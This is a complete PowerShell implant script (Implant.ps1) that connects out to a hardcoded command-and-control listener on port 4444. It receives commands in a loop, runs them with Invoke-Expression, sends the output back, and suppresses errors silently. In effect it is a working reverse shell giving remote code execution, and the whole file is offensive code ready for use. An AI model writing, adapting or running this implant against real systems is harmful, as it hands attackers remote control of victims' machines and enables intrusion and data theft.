# Implant.ps1 (Enhanced Version 3)
#
# Objective: This script connects to a C2 listener, waits for commands, executes
# them using Invoke-Expression, and returns the output.

# --- Configuration ---
# IMPORTANT: Replace with the actual IP address of the C2 listener.
# Using 127.0.0.1 for local testing.
$C2ServerIP = '192.168.56.102'
$C2ServerPort = 4444

# --- Main Connection Logic ---
try {
    $TcpClient = New-Object System.Net.Sockets.TcpClient
    $TcpClient.Connect($C2ServerIP, $C2ServerPort)
    
    $Stream = $TcpClient.GetStream()
    $Reader = [System.IO.StreamReader]::new($Stream)
    $Writer = [System.IO.StreamWriter]::new($Stream)
    $Writer.AutoFlush = $true

    if ($TcpClient.Connected) {
        # Connection is established
    }

    # --- Command Loop ---
    while ($TcpClient.Connected) {
        $Command = $Reader.ReadLine()

        switch ($Command) {
            "dir_structure" {
                $Output = Get-ChildItem -Path . -Recurse | Out-String
                $Writer.WriteLine($Output)
                $Writer.WriteLine("<<END_OF_TRANSMISSION>>")
            }
            "exit" {
                break
            }
            default {
                try {
                    # Execute the command and capture output and errors
                    $Output = Invoke-Expression $Command 2>&1 | Out-String
                }
                catch {
                    # Capture any exceptions
                    $Output = $_.Exception.Message | Out-String
                }
                $Writer.WriteLine($Output)
                $Writer.WriteLine("<<END_OF_TRANSMISSION>>")
            }
        }
    }
}
catch {
    # Silently fail
}
finally {
    # --- Cleanup ---
    if ($Stream) { $Stream.Close() }
    if ($TcpClient) { $TcpClient.Close() }
}